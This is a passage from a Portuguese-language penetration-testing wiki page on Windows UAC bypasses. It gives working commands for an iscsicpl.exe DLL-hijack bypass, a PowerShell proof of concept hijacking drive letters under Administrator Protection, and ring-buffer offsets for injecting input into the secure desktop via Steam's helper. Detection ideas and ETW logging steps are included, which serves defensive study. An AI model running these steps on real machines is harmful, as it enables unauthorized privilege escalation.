3. Provavelmente você precisará **gravar** a DLL em algum **caminho protegido** (como C:\Windows\System32) onde não tenha permissão de gravação. Você pode contornar isso usando:
   1. **wusa.exe**: Windows 7, 8 e 8.1. Ele permite extrair o conteúdo de um arquivo CAB em caminhos protegidos (porque essa ferramenta é executada com um nível de integridade alto).
   2. **IFileOperation**: Windows 10.
4. Prepare um **script** para copiar sua DLL para o caminho protegido e executar o binário vulnerável e autoelevado.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Outra técnica para contornar o UAC

Consiste em observar se um **binário autoelevado** tenta **ler** do **registro** o **nome/caminho** de um **binário** ou **comando** a ser **executado** (isso é mais interessante se o binário procurar essas informações dentro do **HKCU**).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>Contorno do UAC via `SysWOW64\iscsicpl.exe` + sequestro de DLL pelo `PATH` do usuário

O `C:\Windows\SysWOW64\iscsicpl.exe` de 32 bits é um binário **autoelevado** que pode ser explorado para carregar `iscsiexe.dll` conforme a ordem de pesquisa. Se você puder colocar uma `iscsiexe.dll` maliciosa em uma pasta **gravável pelo usuário** e, em seguida, modificar o `PATH` do usuário atual (por exemplo, via `HKCU\Environment\Path`) para que essa pasta seja pesquisada, o Windows poderá carregar a DLL do invasor no processo elevado `iscsicpl.exe` **sem exibir um aviso do UAC**.<sup>[[1]](#references)[[6]](#references)</sup>

Observações práticas:
- Isso é útil quando o usuário atual pertence ao grupo **Administradores** , mas está executando com **Integridade Média** devido ao UAC.
- A cópia em **SysWOW64** é a relevante para esse contorno. Trate a cópia em **System32** como um binário separado e valide seu comportamento de forma independente.
- A técnica combina **autoelevação** com **sequestro pela ordem de pesquisa de DLL**; portanto, o mesmo fluxo de trabalho do ProcMon usado para outros contornos do UAC é útil para validar o carregamento da DLL ausente.

Fluxo mínimo:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Ideias para detecção:
- Gere um alerta para `reg add` / gravações no registro em `HKCU\Environment\Path` seguidas imediatamente pela execução de `C:\Windows\SysWOW64\iscsicpl.exe`.
- Procure por `iscsiexe.dll` em locais **controlados pelo usuário** , como `%TEMP%` ou `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Correlacione as inicializações de `iscsicpl.exe` com processos filhos inesperados ou carregamentos de DLL de fora dos diretórios normais do Windows.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Pesquisas mais recentes que vale a pena verificar separadamente

Algumas cadeias posteriores a 2024 já não se parecem com os clássicos sequestros do registro `HKCU\Software\Classes`. Por exemplo, o envenenamento do cache de contexto de ativação pode encadear um **remapeamento de unidade** e um **redirecionamento de DLL** para passar da integridade média para a alta por meio de interfaces confiáveis ou binários autoelevados, como `ctfmon.exe`, e alvos posteriores, como `fodhelper.exe`. Em vez de reproduzir aqui o grande PoC, confira os exemplos compactos de payload em:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Sequestro da letra da unidade pelo mapa de dispositivos DOS por sessão de logon da Proteção do Administrador (prévia)

> [!NOTE]
> Em agosto de 2026, a Microsoft ainda documenta a Proteção do Administrador como uma **prévia do Insider**: a implementação de outubro de 2025 foi revertida e está planejada para uma data posterior. Confirme se o **Modo de Aprovação do Administrador com proteção do Administrador** está realmente habilitado e se o dispositivo foi reiniciado antes de testar essas cadeias; a string de versão 25H2 padrão, por si só, não comprova que o recurso está ativo.<sup>[[10]](#references)</sup>

Para conhecer toda a superfície de ataque de `RAiLaunchAdminProcess` / UIAccess nas compilações de prévia do Windows 11 25H2, consulte a página dedicada:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

A “Proteção do Administrador” do Windows 11 25H2 usa tokens de administrador sombra com mapas `\Sessions\0\DosDevices/<LUID>` por sessão. O diretório é criado sob demanda por `SeGetTokenDeviceMap` na primeira resolução de `\??`. Se o invasor personificar o token de administrador sombra apenas no nível **SecurityIdentification**, o diretório será criado com o invasor como **proprietário** (herda `CREATOR OWNER`), permitindo links de letras de unidade que têm precedência sobre `\GLOBAL??`.<sup>[[7]](#references)</sup>

**Etapas:**

1. Em uma sessão com poucos privilégios, chame `RAiProcessRunOnce` para iniciar um `runonce.exe` de administrador sombra sem prompt.
2. Duplique seu token primário para um token de **identificação** e personifique-o ao abrir `\??` para forçar a criação de `\Sessions\0\DosDevices/<LUID>` sob a propriedade do invasor.
3. Crie ali um link simbólico `C:` apontando para um armazenamento controlado pelo invasor; os acessos subsequentes ao sistema de arquivos nessa sessão resolverão `C:` para o caminho do invasor, permitindo o sequestro de DLLs/arquivos sem um prompt.

**PoC do PowerShell (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

Em hosts de prévia, a Proteção do Administrador registra aprovações e falhas como eventos ETW **15031** e **15032** no provedor `Microsoft-Windows-LUA`. Os eventos incluem o SID do solicitante, o caminho do aplicativo, o resultado, a conta de administrador gerenciada e o método de autenticação; portanto, tentativas repetidas de exploração ou falhas na automação da interface não passam despercebidas pela telemetria.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Entrada da área de trabalho segura encaminhada por meio de um buffer circular de memória compartilhada gravável

Um auxiliar da área de trabalho segura pode comprometer o prompt do UAC se um usuário de integridade média puder gravar na IPC de entrada. No projeto do Steam descrito, `IClientSecureDesktop::BStartStreaming` inicia `secure_desktop_capture.exe` como SYSTEM em `winsta0\winlogon`. Ele expõe `Global\SecureDesktopInput_mem-IPCWrapper` com acesso `GENERIC_ALL` para o usuário; o auxiliar consome as entradas do buffer circular e chama `SendInput` na área de trabalho segura. Isso é diferente de UIAccess ou de alterar `PromptOnSecureDesktop`: a entrada é encaminhada por um processo que já está em execução nessa área. Consulte a [inicialização da IPC de serviço](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) para saber como o cliente chega a esse manipulador. <sup>[[15]](#references)[[16]](#references)</sup>

O buffer circular tem 128 slots de 173 bytes. Seus contadores de gravação e leitura ficam em `0x414` e `0x418`, com o slot `N` em `0x41c + 173*N`. Defina o primeiro byte do slot como `0` para texto simples, copie uma estrutura `INPUT` de 40 bytes do Windows logo após ele e, em seguida, avance o contador de gravação. Para um administrador de integridade média diante de um prompt de consentimento, um pressionamento e soltura da tecla `Y` pode ativar o controle afirmativo do UAC após iniciar um executável que solicita elevação; isso não pode responder a um prompt de credenciais padrão para usuário comum. O **controle de consentimento continua sendo importante**: o auxiliar só encaminha a entrada depois que o usuário aprova seu prompt `InputEnabled` para o período de autorização atual de 90 dias. Um mapeamento legível e gravável, por si só, não prova que a entrada chega ao prompt; compare o contador de leitura antes e depois de um teste controlado. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft Docs – Como funciona o Controle de Conta de Usuário](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – Coletânea de técnicas para contornar o UAC](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – Scanner de compatibilidade e lançador para contornar o UAC](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI usa IA para gerar backdoors em PowerShell](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Operação TrueChaos: exploração de vulnerabilidade de dia zero contra alvos governamentais do Sudeste Asiático](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Contornando a proteção de administrador do Windows](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – Contornar o UAC usando a tarefa SilentCleanup](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – Métodos para contornar o Always Notify com UnifiedConsent, TabTip e Narrator](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – Proteção de administrador](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Chamando servidores RPC locais do Windows a partir do .NET](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte aprimora o CoolClient com um rootkit de kernel assinado para Windows](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: um trojan para Windows totalmente indetectável, criado para espionar, roubar e aterrorizar](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Girando a válvula](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – PoCs de Girando a válvula](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [PoC original para contornar o UAC do QuickAssist](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Política BrowserExecutableFolder do Microsoft Edge WebView2](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – Contornando a proteção de administrador por meio do abuso do acesso à interface do usuário](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
